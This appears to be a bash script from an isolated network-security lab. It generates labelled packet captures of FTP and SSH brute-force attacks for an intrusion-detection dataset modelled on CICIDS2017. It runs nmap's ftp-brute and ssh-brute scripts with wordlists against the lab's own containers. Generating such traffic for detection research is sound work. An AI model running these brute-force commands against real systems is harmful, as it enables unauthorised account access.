#!/usr/bin/env bash
# Combined brute-force captures: FTP-Patator and SSH-Patator, both using nmap's ftp-brute/
# ssh-brute NSE scripts with the same lab-only user/password list (labuser/Pass123 is the real
# account; the rest is noise, same shape as CICIDS2017's own Patator captures), from the
# attacker container, captured on r1's servers-facing interface. Kept as one file since both
# attacks share the same tool and wordlists; each still writes its own separately-labelled pcap.
#   ftp_patator -> server-b (files.corp.lab, 10.10.10.11), port 21 -- vsftpd only runs here
#   ssh_patator -> server-a (web.corp.lab, 10.10.10.10), port 22 -- sshd runs on every server
# Isolated lab only: internal networks, the lab's own containers as the targets, bounded run
# (fixed user/pass lists, --script-timeout caps the worst case for each).
# Usage: lab/attacks/brute_force.sh <prefix>
#   -> writes lab/captures/<prefix>_{ftp_patator,ssh_patator}.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
ftp_victim=10.10.10.11
ssh_victim=10.10.10.10
init_capture
pick_attacker

echo "== FTP-Patator: ftp-brute over $(wc -l < attacks/wordlists/users.txt) users x $(wc -l < attacks/wordlists/passwords.txt) passwords =="
start_capture "${prefix}_ftp_patator"
$compose exec -T "$attacker" nmap -p21 --script ftp-brute \
  --script-args "userdb=/wordlists/users.txt,passdb=/wordlists/passwords.txt,ftp-brute.timeout=4s" \
  --script-timeout 180s "$ftp_victim" || true
stop_capture "${prefix}_ftp_patator"

echo "== SSH-Patator: ssh-brute over $(wc -l < attacks/wordlists/users.txt) users x $(wc -l < attacks/wordlists/passwords.txt) passwords =="
start_capture "${prefix}_ssh_patator"
$compose exec -T "$attacker" nmap -p22 --script ssh-brute \
  --script-args "userdb=/wordlists/users.txt,passdb=/wordlists/passwords.txt,ssh-brute.timeout=4s" \
  --script-timeout 180s "$ssh_victim" || true
stop_capture "${prefix}_ssh_patator"

echo "done: lab/captures/${prefix}_{ftp_patator,ssh_patator}.pcap"